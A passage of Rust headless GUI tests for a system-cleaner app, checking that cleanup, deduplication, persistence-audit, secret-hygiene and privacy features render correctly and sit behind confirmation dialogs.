    rt.pointer_up(dx, dy);
    rt.frame(0.0);
    assert!(matches!(
        rt.state.confirm_modal.as_ref().map(|m| &m.action),
        Some(GuiConfirmAction::DeleteDiskSnapshot { .. })
    ));
    let (cex, cey) = rt.find("confirm-execute-btn").expect("confirm delete");
    rt.pointer_down(cex, cey);
    rt.pointer_up(cex, cey);
    rt.frame(0.0);
    assert!(rt.state.disk_snapshots.is_empty());

    // Exact duplicates -> Hardlink confirm modal & Reflink dispatch
    let keep_p = PathBuf::from("/tmp/dup_keep.bin");
    let drop_p = PathBuf::from("/tmp/dup_drop.bin");
    rt.update(|s, _tx| {
        s.disk_subview = DiskSubView::Duplicates;
        s.duplicates = Some(DuplicateReport {
            scanned_files: 2,
            groups: vec![DuplicateGroup {
                hash_hex: "abc".to_string(),
                file_size: 4096,
                paths: vec![keep_p.clone(), drop_p.clone()],
                wasted_bytes: 4096,
            }],
            total_wasted_bytes: 4096,
        });
        s.selected_dupe_paths.insert(drop_p.clone());
    });
    rt.frame(0.0);

    let (hx, hy) = rt.find("disk-dupes-hardlink-btn").expect("hardlink btn");
    rt.pointer_down(hx, hy);
    rt.pointer_up(hx, hy);
    rt.frame(0.0);
    assert!(matches!(
        rt.state.confirm_modal.as_ref().map(|m| &m.action),
        Some(GuiConfirmAction::DedupeZeroLoss {
            action: DedupeAction::Hardlink,
            ..
        })
    ));
    assert!(
        rt.state
            .confirm_modal
            .as_ref()
            .is_some_and(|m| m.is_danger && m.requires_checkbox)
    );

    rt.update(|s, _tx| {
        s.confirm_modal = None;
        s.apply_event(CoreEvent::ZeroLossDedupeCompleted(Box::new(
            ZeroLossDedupeReport {
                keep: keep_p.clone(),
                action: DedupeAction::Reflink,
                dry_run: false,
                results: vec![ZeroLossDedupeItemResult {
                    target: drop_p.clone(),
                    action: DedupeAction::Reflink,
                    succeeded: true,
                    skipped_unsupported: false,
                    dry_run: false,
                    reclaimed_bytes: 4096,
                    error: None,
                }],
                total_reclaimed_bytes: 4096,
                succeeded_count: 1,
                skipped_unsupported_count: 0,
                failed_count: 0,
            },
        )));
    });
    assert!(!rt.state.selected_dupe_paths.contains(&drop_p));
    assert!(!rt.state.toasts.is_empty());

    // 3. AppsStartup: Factory Reset, Forced Uninstall, Extensions sub-tab
    let app = InstalledApp {
        name: "Slack".to_string(),
        identifier: "com.tinyspeck.slackmacgap".to_string(),
        version: Some("4.39.0".to_string()),
        install_path: Some(PathBuf::from("/opt/Slack")),
        estimated_size_bytes: Some(120 * 1024 * 1024),
        installed_at: None,
        source: AppSource::Flatpak,
    };
    rt.update(|s, _tx| {
        s.section = GuiSection::AppsStartup;
        s.apps_subview = crate::state::AppsSubView::Uninstaller;
        s.apply_event(CoreEvent::UninstallerReady {
            apps: vec![app.clone()],
            remnants: Vec::new(),
        });
        s.apply_event(CoreEvent::AppFactoryResetReady {
            app: Box::new(app.clone()),
            remnants: vec![AppRemnant {
                app_name: "Slack".to_string(),
                path: PathBuf::from("/tmp/SlackConfig"),
                size_bytes: 4096,
                kind: RemnantKind::Config,
            }],
        });
        s.widgets.inspector_pane.set_open(true);
    });
    rt.frame(0.0);
    rt.frame(0.5);
    assert!(rt.find("apps-factory-reset-btn").is_some());
    assert!(rt.find("app-factory-reset-card").is_some());
    let (fx, fy) = rt
        .find("apps-factory-reset-clean-btn")
        .expect("factory reset clean btn");
    rt.pointer_down(fx, fy);
    rt.pointer_up(fx, fy);
    rt.frame(0.0);
    assert_eq!(
        rt.state.confirm_modal.as_ref().and_then(|m| m.mode),
        Some(DeletionMode::Trash)
    );

    rt.update(|s, _tx| {
        s.confirm_modal = None;
        s.apps_subview = crate::state::AppsSubView::Extensions;
        s.apply_event(CoreEvent::BrowserExtensionsReady(vec![
            BrowserExtensionInfo {
                browser: "Chrome".to_string(),
                profile: "Default".to_string(),
                id: "ext-1".to_string(),
                name: "AdBlocker".to_string(),
                version: "1.0".to_string(),
                description: None,
                path: PathBuf::from("/tmp/ext-1"),
                permissions: vec!["webRequest".to_string()],
                host_permissions: vec!["<all_urls>".to_string()],
                risk_flags: vec!["webRequest".to_string(), "<all_urls>".to_string()],
                size_bytes: 2048,
                enabled: Some(true),
            },
        ]));
    });
    rt.frame(0.0);
    assert!(rt.find("browser-ext-row-0").is_some());
    assert!(rt.find("browser-ext-risk-0").is_some());

    // 4. JunkRadar -> Sentinel Leftover Clean
    rt.update(|s, _tx| {
        s.section = GuiSection::JunkRadar;
        s.radar_subview = crate::state::RadarSubView::Sentinel;
        s.apply_event(CoreEvent::SentinelEventsReady(vec![SentinelEventRecord {
            id: Some(7),
            captured_at: chrono::Utc::now(),
            app_name: "Slack".to_string(),
            trigger_path: "/tmp/Slack.desktop".to_string(),
            event_kind: "app_trashed".to_string(),
            remnant_count: 1,
            remnant_bytes: 4096,
            detail_json: "{}".to_string(),
            acknowledged: false,
        }]));
    });
    rt.frame(0.0);
    assert!(rt.find("sentinel-clean-leftovers-0").is_some());
}

#[test]
fn v0_4_0_dev_caches_subviews_render_and_dispatch() {
    use crate::state::DevCachesSubView;
    use broomie_core::DevInfraInventory;
    use broomie_core::cleaners::{
        AgentStorageEntry, AgentStorageKind, AgentStorageReport, AiModelDuplicateCluster,
        AiModelEntry, AiModelInventory, AiModelRuntime, AndroidGradleEntry, AndroidGradleInventory,
        AndroidGradleKind, ContainerInventory, DockerDfBreakdown, GitHygieneReport,
        GitRepoBloatInfo, GitWorktreeInfo, RiskLevel, ToolchainInventory, ToolchainStoreEntry,
        ToolchainStoreKind, VmCompactionPlan, VmDiskEntry, VmDiskInventory, VmDiskKind,
        VmDiskRuntime, XcodeArtifactEntry, XcodeArtifactKind, XcodeInventory,
    };

    let backend = MockCoreBackend::new();
    let mut state = GuiState::new(backend.profile(), backend.config());
    state.section = GuiSection::DevCaches;
    state.dev_caches_subview = DevCachesSubView::AiModels;

    let m1 = AiModelEntry {
        id: "ai.hf:qwen".to_string(),
        runtime: AiModelRuntime::HuggingFace,
        model_name: "Qwen/Qwen2.5-Coder-7B".to_string(),
        quant: Some("Q4_K_M".to_string()),
        size_bytes: 4_000_000_000,
        last_used: None,
        path: PathBuf::from("/tmp/hf/qwen.gguf"),
        blob_paths: Vec::new(),
        sha256: Some("b".repeat(64)),
        is_orphan: false,
    };
    let m2 = AiModelEntry {
        id: "ai.lms:qwen".to_string(),
        runtime: AiModelRuntime::LmStudio,
        model_name: "qwen2.5-coder-7b.gguf".to_string(),
        quant: Some("Q4_K_M".to_string()),
        size_bytes: 4_000_000_000,
        last_used: None,
        path: PathBuf::from("/tmp/lms/qwen.gguf"),
        blob_paths: Vec::new(),
        sha256: Some("b".repeat(64)),
        is_orphan: false,
    };
    let orphan = AiModelEntry {
        id: "ai.ollama:orphan".to_string(),
        runtime: AiModelRuntime::Ollama,
        model_name: "sha256-deadbeef".to_string(),
        quant: None,
        size_bytes: 512_000_000,
        last_used: None,
        path: PathBuf::from("/tmp/ollama/blobs/sha256-deadbeef"),
        blob_paths: Vec::new(),
        sha256: None,
        is_orphan: true,
    };

    state.apply_event(CoreEvent::AiModelsReady(Box::new(AiModelInventory {
        models: vec![m1.clone(), m2.clone()],
        orphan_blobs: vec![orphan],
        duplicate_clusters: vec![AiModelDuplicateCluster {
            sha256_or_key: "b".repeat(64),
            size_bytes: 4_000_000_000,
            reclaimable_bytes: 4_000_000_000,
            entries: vec![m1, m2],
        }],
        total_bytes: 8_512_000_000,
        orphan_bytes: 512_000_000,
        duplicate_reclaimable_bytes: 4_000_000_000,
    })));

    let mut rt = new_headless_runtime(state, (1280.0, 900.0));
    rt.frame(0.0);
    assert!(rt.find("dev-caches-subview-tabs").is_some());
    assert!(rt.find("ai-model-row-0").is_some());
    assert!(rt.find("ai-orphan-row-0").is_some());
    assert!(rt.find("ai-dup-cluster-0").is_some());
    assert!(rt.find("ai-dup-reflink-btn-0").is_some());

    let (ox, oy) = rt
        .find("ai-models-clean-orphans-btn")
        .expect("clean ai orphans btn");
    rt.pointer_down(ox, oy);
    rt.pointer_up(ox, oy);
    rt.frame(0.0);
    assert!(matches!(
        rt.state.confirm_modal.as_ref().map(|m| &m.action),
        Some(GuiConfirmAction::CleanItems {
            section: GuiSection::DevCaches,
            ..
        })
    ));

    // Agent Storage sub-tab
    rt.update(|s, _tx| {
        s.confirm_modal = None;
        s.dev_caches_subview = DevCachesSubView::AgentStorage;
        s.apply_event(CoreEvent::AgentStorageReady(Box::new(AgentStorageReport {
            entries: vec![
                AgentStorageEntry {
                    id: "agent.cursor:state".to_string(),
                    agent_name: "Cursor".to_string(),
                    kind: AgentStorageKind::CursorStateDb,
                    path: PathBuf::from("/tmp/.config/Cursor/state.vscdb"),
                    size_bytes: 200_000_000,
                    item_count: 1,
                    age_days: 0,
                    safe_action_hint: "SQLite VACUUM".to_string(),
                    can_vacuum: true,
                    is_selected_by_default: false,
                },
                AgentStorageEntry {
                    id: "agent.claude:transcripts".to_string(),
                    agent_name: "Claude Code".to_string(),
                    kind: AgentStorageKind::ClaudeTranscripts,
                    path: PathBuf::from("/tmp/.claude/projects"),
                    size_bytes: 50_000_000,
                    item_count: 12,
                    age_days: 45,
                    safe_action_hint: "Trash stale transcripts".to_string(),
                    can_vacuum: false,
                    is_selected_by_default: true,
                },
            ],
            total_bytes: 250_000_000,
            advisories: vec!["cleanupPeriodDays unset".to_string()],
        })));
    });
    rt.frame(0.0);
    assert!(rt.find("agent-storage-row-0").is_some());
    assert!(rt.find("agent-storage-row-1").is_some());
    let (ax, ay) = rt
        .find("agent-storage-clean-btn")
        .expect("agent storage clean btn");
    rt.pointer_down(ax, ay);
    rt.pointer_up(ax, ay);
    rt.frame(0.0);
    assert!(rt.state.confirm_modal.is_some());

    // Git Hygiene sub-tab
    rt.update(|s, _tx| {
        s.confirm_modal = None;
        s.dev_caches_subview = DevCachesSubView::GitHygiene;
        s.apply_event(CoreEvent::GitHygieneReady(Box::new(GitHygieneReport {
            repos: vec![GitRepoBloatInfo {
                repo_root: PathBuf::from("/tmp/repo"),
                git_dir_bytes: 300_000_000,
                objects_bytes: 250_000_000,
                lfs_bytes: 0,
                loose_objects_estimate: 512,
                is_dirty: true,
                untracked_count: 2,
                stash_count: 1,
                branch: Some("main".to_string()),
                recommendations: vec!["Run git gc --auto".to_string()],
            }],
            worktrees: vec![GitWorktreeInfo {
                repo_root: PathBuf::from("/tmp/repo"),
                worktree_name: "agent-wt".to_string(),
                worktree_path: PathBuf::from("/tmp/wt-missing"),
                gitdir_admin_path: PathBuf::from("/tmp/repo/.git/worktrees/agent-wt"),
                is_orphaned: true,
                is_prunable: true,
                is_stale_agent_worktree: true,
                size_bytes: 10_000_000,
                branch: Some("feat/wt".to_string()),
            }],
            total_orphaned_worktree_bytes: 10_000_000,
            total_bloated_git_bytes: 300_000_000,
        })));
    });
    rt.frame(0.0);
    assert!(rt.find("git-worktree-row-0").is_some());
    assert!(rt.find("git-worktree-stale-agent-0").is_some());
    assert!(rt.find("git-repo-row-0").is_some());
    let (gx, gy) = rt
        .find("git-hygiene-clean-wt-btn")
        .expect("git clean wt btn");
    rt.pointer_down(gx, gy);
    rt.pointer_up(gx, gy);
    rt.frame(0.0);
    assert!(rt.state.confirm_modal.is_some());

    // DevInfra sub-tab
    rt.update(|s, _tx| {
        s.confirm_modal = None;
        s.dev_caches_subview = DevCachesSubView::DevInfra;
        s.apply_event(CoreEvent::DevInfraReady(Box::new(DevInfraInventory {
            xcode: XcodeInventory {
                entries: vec![XcodeArtifactEntry {
                    id: "xcode:dd".to_string(),
                    kind: XcodeArtifactKind::DerivedData,
                    name: "DerivedData".to_string(),
                    path: PathBuf::from("/tmp/DerivedData"),
                    size_bytes: 1_000_000,
                    file_count: 10,
                    is_unavailable: false,
                    risk: RiskLevel::Safe,
                    note: "Safe".to_string(),
                }],
                total_bytes: 1_000_000,
                reclaimable_bytes: 1_000_000,
                unavailable_simulator_count: 0,
                runtime_dmg_count: 0,
            },
            android_gradle: AndroidGradleInventory {
                entries: vec![AndroidGradleEntry {
                    id: "gradle:cache".to_string(),
                    kind: AndroidGradleKind::GradleCaches,
                    name: "Gradle Caches".to_string(),
                    version: Some("8.10".to_string()),
                    path: PathBuf::from("/tmp/.gradle"),
                    size_bytes: 500_000,
                    file_count: 20,
                    is_superseded: false,
                    risk: RiskLevel::Safe,
                    note: "Safe".to_string(),
                }],
                total_bytes: 500_000,
                ndk_versions: vec!["27".to_string()],
                avd_names: vec!["Pixel".to_string()],
                gradle_dist_count: 1,
            },
            toolchains: ToolchainInventory {
                entries: vec![ToolchainStoreEntry {
                    id: "tc:pnpm".to_string(),
                    kind: ToolchainStoreKind::Pnpm,
                    name: "pnpm CAS".to_string(),
                    path: PathBuf::from("/tmp/pnpm"),
                    apparent_bytes: 2_000_000,
                    dedup_bytes: 1_000_000,
                    hardlink_saved_bytes: 1_000_000,
                    file_count: 50,
                    uses_hardlink_cas: true,
                    note: "CAS".to_string(),
                }],
                total_apparent_bytes: 2_000_000,
                total_dedup_bytes: 1_000_000,
                total_hardlink_saved_bytes: 1_000_000,
            },
            containers: ContainerInventory {
                runtime: None,
                breakdown: DockerDfBreakdown::default(),
                images_reclaimable_bytes: 100,
                containers_reclaimable_bytes: 200,
                volumes_reclaimable_bytes: 300,
                buildx_reclaimable_bytes: 400,
                total_reclaimable_bytes: 1_000,
                inactive_buildx_builders: vec!["old-builder".to_string()],
                buildx_builders: Vec::new(),
                images: Vec::new(),
                volumes: Vec::new(),
                notes: vec!["Sandbox container openhands-runtime detected".to_string()],
            },
            vm_disks: VmDiskInventory {
                disks: vec![VmDiskEntry {
                    id: "vm:wsl".to_string(),
                    runtime: VmDiskRuntime::Wsl2,
                    legacy_kind: Some(VmDiskKind::Wsl2Vhdx),
                    label: "Ubuntu WSL2".to_string(),
                    path: PathBuf::from("/tmp/ext4.vhdx"),
                    apparent_bytes: 10_000_000,
                    physical_bytes: 4_000_000,
                    reclaimable_estimate_bytes: 2_000_000,
                    sparse_vhd_enabled: Some(true),
                    compaction_plan: VmCompactionPlan {
                        tool: "Optimize-VHD".to_string(),
                        commands: vec!["wsl --shutdown".to_string()],
                        requires_shutdown: true,
                        note: "Compact VHDX offline".to_string(),
                    },
                }],
                total_apparent_bytes: 10_000_000,
                total_physical_bytes: 4_000_000,
                wsl_sparse_vhd_enabled: Some(true),
                advisories: Vec::new(),
            },
        })));
    });
    rt.frame(0.0);
    assert!(rt.find("dev-infra-mobile-card").is_some());
    assert!(rt.find("dev-infra-toolchains-card").is_some());
    assert!(rt.find("dev-infra-containers-card").is_some());
    assert!(rt.find("dev-infra-container-note-0").is_some());
    assert!(rt.find("dev-infra-vm-card").is_some());
    assert!(rt.find("vm-compact-cmd-0-0").is_some());
}

#[test]
fn v0_4_0_persistence_audit_and_virustotal_gate_render() {
    use broomie_core::VirusTotalHashVerdict;
    use broomie_core::analyzer::{
        PersistenceAuditReport, PersistenceCategory, PersistenceEntry, PersistenceScope,
    };
    use broomie_core::platform::{BinaryTrustInfo, TrustStatus};

    let backend = MockCoreBackend::new();
    let mut state = GuiState::new(backend.profile(), backend.config());
    assert!(state.persistence_hide_verified_os);
    state.section = GuiSection::AppsStartup;
    state.apps_subview = crate::state::AppsSubView::Persistence;

    let os_entry = PersistenceEntry {
        id: "sys:sshd".to_string(),
        name: "sshd.service".to_string(),
        category: PersistenceCategory::SystemdSystemUnit,
        scope: PersistenceScope::System,
        enabled: true,
        definition_path: None,
        executable_path: Some(PathBuf::from("/usr/bin/sshd")),
        command_line: None,
        trust: BinaryTrustInfo {
            status: TrustStatus::VerifiedOs,
            publisher: Some("openssh".to_string()),
            authority: Some("pacman".to_string()),
            sha256: Some("a".repeat(64)),
            detail: "Verified OS package".to_string(),
        },
        risk_notes: Vec::new(),
    };
    let unsigned_entry = PersistenceEntry {
        id: "user:helper".to_string(),
        name: "custom-helper".to_string(),
        category: PersistenceCategory::XdgAutostart,
        scope: PersistenceScope::User,
        enabled: true,
        definition_path: None,
        executable_path: Some(PathBuf::from("/home/user/.local/bin/helper")),
        command_line: None,
        trust: BinaryTrustInfo {
            status: TrustStatus::Unsigned,
            publisher: None,
            authority: None,
            sha256: Some("b".repeat(64)),
            detail: "Unsigned".to_string(),
        },
        risk_notes: vec!["unsigned executable".to_string()],
    };

    state.apply_event(CoreEvent::PersistenceAuditReady(Box::new(
        PersistenceAuditReport {
            entries: vec![os_entry, unsigned_entry],
            total_count: 2,
            verified_os_count: 1,
            verified_third_party_count: 0,
            unsigned_count: 1,
            invalid_sig_count: 0,
            missing_binary_count: 0,
        },
    )));
    assert_eq!(state.filtered_persistence_entries().len(), 1);

    let mut rt = new_headless_runtime(state, (1280.0, 900.0));
    rt.frame(0.0);
    assert!(rt.find("persistence-row-0").is_some());
    assert!(rt.find("persistence-row-1").is_none());
    // VirusTotal button hidden when API key is unset
    assert!(rt.find("persistence-vt-lookup-btn-0").is_none());

    // Toggle Hide Verified OS -> reveals Verified OS row
    let (sx, sy) = rt
        .find("persistence-hide-verified-os-switch")
        .expect("hide verified os switch");
    rt.pointer_down(sx, sy);
    rt.pointer_up(sx, sy);
    rt.frame(0.0);
    assert!(!rt.state.persistence_hide_verified_os);
    assert!(rt.find("persistence-row-1").is_some());

    // Enable VirusTotal API key -> lookup button appears + verdict renders
    rt.update(|s, _tx| {
        s.config.virustotal_api_key = Some("opt-in-vt-key".to_string());
        s.apply_event(CoreEvent::VirusTotalHashReady(VirusTotalHashVerdict {
            sha256: "b".repeat(64),
            malicious: 0,
            suspicious: 0,
            harmless: 10,
            undetected: 50,
            permalink: "https://www.virustotal.com/gui/file/bbbb".to_string(),
            detail: "clean verdict".to_string(),
        }));
    });
    rt.frame(0.0);
    assert!(rt.find("persistence-vt-lookup-btn-0").is_some());
    assert!(rt.find("persistence-vt-verdict").is_some());
}

#[test]
fn v0_4_0_cleaner_privacy_nist_plan_and_settings_redaction() {
    use broomie_core::analyzer::{
        AppPermissionEntry, PermissionCategory, PrivacyPermissionsReport, SecretFindingKind,
        SecretHygieneFinding, SecretHygieneReport, SecretSeverity,
    };
    use broomie_core::build_cleanup_plan;
    use broomie_core::cleaners::privacy::{
        FileMetadataReport, MetadataFinding, MetadataFormat, MetadataScrubResult, OsTraceEntry,
        OsTraceKind,
    };
    use broomie_core::platform::VolumeSanitizationProfile;

    let backend = MockCoreBackend::new();
    let mut state = GuiState::new(backend.profile(), backend.config());
    state.section = GuiSection::Cleaner;
    state.deletion_mode = DeletionMode::Shred;

    let plan = build_cleanup_plan(ScanProfile::Quick, DeletionMode::Trash, Vec::new())
        .expect("build cleanup plan");
    state.apply_event(CoreEvent::CleanupPlanReady(Box::new(plan)));
    state.apply_event(CoreEvent::VolumeSanitizationReady(
        VolumeSanitizationProfile {
            is_ssd: Some(true),
            is_cow_fs: true,
            filesystem: Some("apfs".to_string()),
            nist_guidance: "Use FileVault cryptographic erase.".to_string(),
        },
    ));
    state.apply_event(CoreEvent::OsTracesReady(vec![OsTraceEntry {
        id: "trace:xbel".to_string(),
        kind: OsTraceKind::RecentFilesXbel,
        name: "recently-used.xbel".to_string(),
        path: PathBuf::from("/tmp/recently-used.xbel"),
        size_bytes: 4096,
        safe_to_clean: true,
        note: "Safe".to_string(),
    }]));
    state.apply_event(CoreEvent::SecretHygieneReady(Box::new(
        SecretHygieneReport {
            findings: vec![
                SecretHygieneFinding {
                    id: "sec:token".to_string(),
                    kind: SecretFindingKind::ShellHistoryToken,
                    severity: SecretSeverity::High,
                    rule_id: "github_pat".to_string(),
                    path: PathBuf::from("/tmp/.zsh_history"),
                    line_number: Some(12),
                    redacted_preview: "ghp_****9z".to_string(),
                    remediation: "Revoke".to_string(),
                    can_fix_permissions: false,
                },
                SecretHygieneFinding {
                    id: "sec:ssh".to_string(),
                    kind: SecretFindingKind::WeakSshKeyPermissions,
                    severity: SecretSeverity::High,
                    rule_id: "ssh_weak_key_permissions".to_string(),
                    path: PathBuf::from("/tmp/.ssh/id_ed25519"),
                    line_number: None,
                    redacted_preview: "mode=0644".to_string(),
                    remediation: "chmod 0600".to_string(),
                    can_fix_permissions: true,
                },
            ],
            scanned_files: 4,
            high_count: 2,
            medium_count: 0,
            low_count: 0,
        },
    )));
    state.apply_event(CoreEvent::PrivacyPermissionsReady(Box::new(
        PrivacyPermissionsReport {
            entries: vec![AppPermissionEntry {
                app_id: "org.app.Test".to_string(),
                app_name: "TestApp".to_string(),
                category: PermissionCategory::Camera,
                granted: true,
                source: "flatpak-user-override".to_string(),
                detail: "device=all".to_string(),
            }],
            source_notes: vec!["Flatpak overrides inspected".to_string()],
        },
    )));
    state.apply_event(CoreEvent::FileMetadataReady(Box::new(FileMetadataReport {
        path: PathBuf::from("/tmp/photo.jpg"),
        format: MetadataFormat::Jpeg,
        findings: vec![MetadataFinding {
            key: "EXIF:GPS".to_string(),
            summary: "GPS present".to_string(),
            sensitive: true,
        }],
        has_gps: true,
        removable_bytes: 2048,
        supported_for_scrub: true,
    })));
    state.apply_event(CoreEvent::MetadataScrubCompleted(vec![
        MetadataScrubResult {
            path: PathBuf::from("/tmp/photo.jpg"),
            format: MetadataFormat::Jpeg,
            bytes_before: 10000,
            bytes_after: 7952,
            chunks_removed: 1,
            dry_run: true,
            scrubbed: false,
            note: "Dry-run".to_string(),
        },
    ]));

    let mut rt = new_headless_runtime(state, (1280.0, 3200.0));
    rt.frame(0.0);
    assert!(rt.find("cleaner-nist-guidance").is_some());
    assert!(rt.find("plan-sha256-copy").is_some());
    assert!(rt.find("plan-dry-run-btn").is_some());

    // Open Privacy & Hygiene drawer via toolbar toggle button
    let (dx, dy) = rt
        .find("cleaner-privacy-drawer-btn")
        .expect("privacy drawer btn");
    rt.pointer_down(dx, dy);
    rt.pointer_up(dx, dy);
    rt.frame(0.0);
    assert!(rt.state.privacy_hygiene_drawer_open);
    assert!(rt.find("privacy-os-traces-card").is_some());
    assert!(rt.find("privacy-secret-hygiene-card").is_some());
    assert!(rt.find("privacy-permissions-card").is_some());
    assert!(rt.find("privacy-metadata-scrub-card").is_some());

    // Clicking Fix SSH Perms gates behind ConfirmModal
    let (sx, sy) = rt
        .find("privacy-fix-ssh-perms-btn-1")
        .expect("fix ssh perms btn");
    rt.pointer_down(sx, sy);
    rt.pointer_up(sx, sy);
    rt.frame(0.0);
    assert!(matches!(
        rt.state.confirm_modal.as_ref().map(|m| &m.action),
        Some(GuiConfirmAction::FixSshKeyPermissions { dry_run: false, .. })
    ));

    // Clicking Scrub Metadata gates behind ConfirmModal
    rt.update(|s, _tx| {
        s.confirm_modal = None;
    });
    rt.frame(0.0);
    let (mx, my) = rt
        .find("privacy-metadata-scrub-btn")
        .expect("scrub metadata btn");
    rt.pointer_down(mx, my);
    rt.pointer_up(mx, my);
    rt.frame(0.0);
    assert!(matches!(
        rt.state.confirm_modal.as_ref().map(|m| &m.action),
        Some(GuiConfirmAction::ScrubFileMetadata { dry_run: false, .. })
    ));

    // Settings masked VirusTotal API key never leaks raw secret in Debug/logs/status
    let secret = "vt-raw-secret-never-logged-987654";
    rt.update(|s, tx| {
        s.confirm_modal = None;
        s.section = GuiSection::Settings;
        s.settings_tab = crate::state::SettingsTab::SmartCareRules;
        crate::app::dispatch_headless(
            s,
            tx,
            crate::state::GuiAction::SetVirusTotalApiKey(secret.to_string()),
        );
    });
    rt.frame(0.0);
    assert!(rt.find("settings-virustotal").is_some());
    assert!(rt.find("settings-vt-status-pill").is_some());
    assert!(rt.state.settings_dirty);
    let dbg_cfg = format!("{:?}", rt.state.settings_draft);
    assert!(!dbg_cfg.contains(secret));
    assert!(dbg_cfg.contains("[REDACTED]"));
    assert!(!rt.state.status_message.contains(secret));
    assert!(rt.state.diagnostic_logs.iter().all(
        |d| !d.message.contains(secret) && !d.detail.as_deref().unwrap_or("").contains(secret)
    ));
}

#[test]
fn headless_v0_5_0_uninstall_ux_error_traceability_and_adaptive_paging() {
    use broomie_core::analyzer::{AppRemnant, AppSource, InstalledApp, RemnantKind};
    use chrono::{TimeZone, Utc};

    assert!(
        crate::views::responsive_list_page_size(1440.0, 310.0, 56.0)
            > crate::views::responsive_list_page_size(700.0, 310.0, 56.0)
    );

    let mut state = GuiState::from_backend(&MockCoreBackend::new());
    state.section = GuiSection::AppsStartup;
    state.apps_subview = crate::state::AppsSubView::Uninstaller;
    state.list_pages.insert(GuiListKind::AppsInstalled, 2);

    let apps: Vec<InstalledApp> = (0..18)
        .map(|i| InstalledApp {
            name: if i == 0 {
                "AlphaTool".to_string()
            } else if i == 1 {
                "ZetaSuite".to_string()
            } else {
                format!("App_{i:02}")
            },
            identifier: format!("com.example.app{i:02}"),
            version: Some(format!("1.{i}.0")),
            install_path: Some(PathBuf::from(format!("/opt/apps/app_{i:02}"))),
            estimated_size_bytes: Some(((19 - i) as u64) * 1024 * 1024),
            installed_at: Some(
                Utc.with_ymd_and_hms(2026, 1, (i as u32 % 28) + 1, 12, 0, 0)
                    .unwrap(),
            ),
            source: if i % 2 == 0 {
                AppSource::Flatpak
            } else {
                AppSource::Pacman
            },
        })
        .collect();
    let remnants = vec![AppRemnant {
        app_name: "AlphaTool".to_string(),
        path: PathBuf::from("/tmp/alpha_cache"),
        size_bytes: 2 * 1024 * 1024,
        kind: RemnantKind::Cache,
    }];
    state.apply_event(CoreEvent::UninstallerReady { apps, remnants });
    state.selected_app_id = Some("com.example.app00".to_string());
    state.widgets.inspector_pane.set_open(true);

    // Structured error recording
    state.record_command_error(
        "broomie_analyzer::uninstaller",
        "Apps & Startup / Uninstaller -> ListInstalledApps",
        super::TaskSlot::Apps,
        "permission denied",
    );
    let diag = state.diagnostic_logs.first().expect("recorded diagnostic");
    assert_eq!(diag.source, "broomie_gui::core");
    assert_eq!(
        diag.message,
        "[Apps & Startup / Uninstaller -> ListInstalledApps] permission denied"
    );
    let detail = diag.detail.as_deref().expect("structured detail");
    for needle in [
        "module=broomie_analyzer::uninstaller",
        "feature=Apps & Startup / Uninstaller -> ListInstalledApps",
        "section=AppsStartup",
        "task_slot=Apps",
        "backend=Standalone",
    ] {
        assert!(detail.contains(needle), "missing {needle} in {detail}");
    }

    // Virtualized Table mounts visible rows on compact viewport + Inspector shows App/Total size & Installed date
    let mut compact_rt = new_headless_runtime(state.clone(), (1280.0, 700.0));
    compact_rt.frame(0.0);
    compact_rt.frame(0.5);
    assert!(compact_rt.find("apps-search-input").is_some());
    assert!(compact_rt.find("apps-sort-size").is_some());
    assert!(compact_rt.find("apps-sort-date").is_some());
    assert!(compact_rt.find("installed-app-0").is_some());
    assert!(compact_rt.find("app-inspector").is_some());
    let tree = compact_rt.accessibility_tree();
    let compact_labels: Vec<String> = tree
        .nodes
        .iter()
        .filter_map(|(_, node)| node.label().map(str::to_owned))
        .collect();
    assert!(compact_labels.iter().any(|l| l.contains("Remnants")));
    assert!(compact_labels.iter().any(|l| l.contains("Installed")));

    // Tall viewport renders smoothly with virtualized table (no manual pagination controls)
    let mut tall_rt = new_headless_runtime(state, (1280.0, 1440.0));
    tall_rt.frame(0.0);
    tall_rt.frame(0.5);
    assert!(tall_rt.find("installed-app-0").is_some());
    assert!(tall_rt.find("apps-installed-next-page").is_none());

    // Clicking Size defaults to Desc, then clicking again toggles Asc
    let (sx, sy) = tall_rt.find("apps-sort-size").expect("sort size btn");
    tall_rt.pointer_down(sx, sy);
    tall_rt.pointer_up(sx, sy);
    tall_rt.frame(0.0);
    assert_eq!(tall_rt.state.apps_sort_by, crate::state::AppSortBy::Size);
    assert!(tall_rt.state.apps_sort_desc);
    assert_eq!(
        tall_rt.state.filtered_installed_apps()[0].identifier,
        "com.example.app00"
    );

    let (sx2, sy2) = tall_rt.find("apps-sort-size").expect("sort size btn 2");
    tall_rt.pointer_down(sx2, sy2);
    tall_rt.pointer_up(sx2, sy2);
    tall_rt.frame(0.0);
    assert!(!tall_rt.state.apps_sort_desc);
    assert_eq!(
        tall_rt.state.filtered_installed_apps()[0].identifier,
        "com.example.app17"
    );

    // Uninstaller search query filters by version / install_path / name and resets page
    tall_rt.update(|s, tx| {
        s.list_pages.insert(GuiListKind::AppsInstalled, 3);
        super::dispatch_headless(
            s,
            tx,
            crate::state::GuiAction::SetAppsSearchQuery("app_15".to_string()),
        );
    });
    tall_rt.frame(0.0);
    assert!(
        !tall_rt
            .state
            .list_pages
            .contains_key(&GuiListKind::AppsInstalled)
    );
    let filtered = tall_rt.state.filtered_installed_apps();
    assert_eq!(filtered.len(), 1);
    assert_eq!(filtered[0].identifier, "com.example.app15");
}

#[test]
fn headless_v0_5_0_space_lens_upgrade_ddrescue_partitions_and_telemetry() {
    use broomie_core::analyzer::{
        ApfsLocalSnapshotEntry, BundlePackageEntry, DiskColorMode, DiskTreeNode, MachineBundle,
        MachineBundleDiff, UniversalUpgradeCandidate, UpgradeDecision, UpgradePlan,
        UpgradePlanItem, UpgradePolicy, VolumeSpaceBreakdown,
    };
    use broomie_core::monitor::{
        AppleSiliconSensors, BandwidthCaptureMode, BootPhaseKind, BootPhaseSpan, BootProfileReport,
        DeepSensorsSnapshot, GpuDeviceTelemetry, LinuxPsiMetrics, ProcessBandwidthEntry,
        ProcessBandwidthSnapshot, ProcessGpuUsage, PsiMetricLine, PsiResourceMetrics,
        RemoteHostTraffic,
    };
    use broomie_core::recovery::{
        BadSectorHeatmap, DdrescuePhase, DdrescueProgress, DdrescueSummary, HeatmapBin,
        LostPartitionCandidate, LostPartitionReport, LostPartitionStatus, PartitionConfidence,
        PartitionDiscoverySource, PartitionScheme,
    };
    use broomie_core::{
        PreUpgradeSnapshotOutcome, UniversalUpgradeApplyResult, UpgradeItemExecOutcome,
    };
    use chrono::Utc;

    let mut state = GuiState::from_backend(&MockCoreBackend::new());

